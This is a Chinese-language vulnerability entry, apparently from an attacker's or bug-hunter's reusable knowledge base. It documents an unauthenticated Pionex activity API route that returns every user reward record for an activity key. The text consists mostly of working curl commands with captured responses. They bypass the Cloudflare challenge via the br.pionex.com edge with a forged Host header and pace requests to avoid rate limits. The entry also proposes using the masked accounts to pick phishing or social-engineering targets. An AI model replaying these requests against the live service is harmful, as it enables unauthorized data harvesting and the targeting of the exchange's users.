# Pionex 孤儿路由 /activity-api/common/{activity}/reward_record：匿名全量读取用户领奖记录

## 0. 一句话结论

旧版 pay 前端 SDK 使用的领奖记录接口 `getActivityRewardRecord`（代码内 `authType: AuthType.None`）
在当前 www / accounts 构建中已从客户端完全移除，但服务端仍注册。
匿名 GET 一次即返回该活动下**全部**用户领奖记录（掩码账号、reward_id、origin_reward_id、timestamp、count），
`uid` / `account` / 分页参数全部被忽略，无分页、无主体绑定。

等级：low —— 数据为掩码账号（如 `lsg2**`、`Petr*`），不含 uid、邮箱、金额、余额、订单、私钥；
价值在于活动参与度统计与账号存在性/活跃度侧写。

## 1. 前置条件

- 目标业务面：`www.pionex.com` / `accounts.pionex.com`，实际经 CDN 边缘回源：
  `br.pionex.com` → CloudFront → Apache APISIX/3.13.0 → Envoy → Go/Gin 后端。
  响应头 `x-envoy-upstream-service-time` 存在即可证明是真回源，而非边缘静态伪造。
- **必须显式带 `Host: www.pionex.com`**。直连 `https://www.pionex.com/...` 会触发 Cloudflare
  托管质询（403 / JS 挑战），拿不到后端响应。
- 无需 Cookie / Authorization / token / Referer。
- 节流：单线程，≤1 req/3s；该面按活动 key 维度的数据量小，不需要并发。

## 2. 核心复现

```bash
curl -sS "https://br.pionex.com/activity-api/common/Memory-2607/reward_record" \
  -H "Host: www.pionex.com" \
  -H "User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36" \
  -H "Connection: close"
```

实际响应（HTTP/1.1 200，11560B，节选）：

```json
{"code":0,"reason":"","message":"ok","data":{"items":[
  {"lottery_key":"Memory-2607","account":"lsg2**","reward_id":20,"origin_reward_id":"20","timestamp":1784893925,"count":0},
  {"lottery_key":"Memory-2607","account":"Petr*","reward_id":20,"origin_reward_id":"20","timestamp":1784873752,"count":0}
  ... 共 91 条
]}}
```

判据：
1. 无任何凭据，状态码 200，业务码 `code:0`，`data.items` 直接是业务记录数组；
2. 单次响应即全量（91 条集中在 11560B 内），响应里没有 `page/next_token/total` 一类分页字段；
3. `account` 已做掩码（保留前 3–4 字符 + `*`/`**`），但仍可用于账号存在性与昵称模式侧写。

## 3. 负向对照：不是 IDOR，是"无主体绑定 + 无分页"

```bash
for q in "" "?uid=2147483646" "?account=lsg2" "?page_token=x&limit=20" "?t=21242"; do
  echo -n "$q  "
  curl -sS "https://br.pionex.com/activity-api/common/Memory-2607/reward_record$q" \
    -H "Host: www.pionex.com" | tee /tmp/r.json | wc -c
  sha256sum /tmp/r.json | cut -c1-16
done
```

本环境结果：全部 `200 / 11560B / sha256[:16]=78fac46c30207343`，逐字节相同。

结论：服务端完全忽略客户端传入的主体与分页参数，固定返回该 activity key 的全量记录。
因此**不要**再往"对象级 IDOR 遍历 uid"方向投入——遍历 uid 拿不到新数据。

## 4. 通配路由确认（免枚举真实活动 key）

```bash
curl -sS "https://br.pionex.com/activity-api/common/zzprobe21242/reward_record" \
  -H "Host: www.pionex.com"
```

实际响应（200，63B）：

```json
{"code":0,"reason":"","message":"ok","data":{"items":[]}}
```

`{activity}` 为通配段，任意 key 都进同一 handler，仅 `lottery_key` 过滤结果不同。
⇒ 不必先爆破/枚举真实活动 key 也能确认接口存在；反之，拿到任意真实 key 即为一次全量读取。

## 5. 孤儿路由取证（解释为何前端爬不到）

- 旧构建 pay `main.20260922.455`：`/activity-api/common/` 与 `reward_record` 共 3 处命中，
  对应 `getActivityRewardRecord`，`authType: AuthType.None`。
- 当前构建 www `live_www_main 20261110.2495`、accounts `v2026.10.22 + 707`：
  两者出现次数均为 **0**。

即前端已彻底删除该 SDK 路径，服务端未清理 = 暴露面只存在于 HTTP 层。
这也是"扫前端 JS 找不到、但接口仍在"的典型来源，排查时应从**历史构建产物 / 旧 SDK / 旧活动落地页**里挖路径。

## 6. 影响与边界

- 泄露：掩码账号、活动 key、reward_id、领奖时间戳、count。
- 不泄露：uid、邮箱、完整昵称、金额/余额、订单、地址、私钥。
- 可用于：活动参与度统计、账号存在性/活跃度侧写、识别高活跃账号作为后续社工/钓鱼目标筛选依据（请勿超出授权范围）。
- 该接口只读；同一 activity-api 前缀下的写路径有 accessToken 门禁（见同族条目），不必再投入。

## 7. 失败时的常见原因

| 现象 | 原因 |
|---|---|
| Cloudflare 质询页 / 403 HTML | 没带 `Host: www.pionex.com`，或直接打了 www 而非 br 边缘 |
| 404 / SPA 首页 | 边缘未回源，或该 handler 已随版本下线 |
| 200 但 `{"items":[]}` | handler 在、该 activity key 无领奖记录；换真实 key 重试 |
| 429 / 连接重置 | 请求过快，降到 ≤1 req/3s |

## 8. 同族条目

- `pionex-activity-api-orphan-rank-common-struct-leak`（id 639）：同前缀 `/activity-api/{activity}/rank`
  回显 Go 结构体 `RankingReq`，`common` 根路由泄露活动公开元数据 —— 只到"内部实现/元数据泄露"。
- 本条是该族里**实际回吐用户数据**的端点，复用时以本条为准。
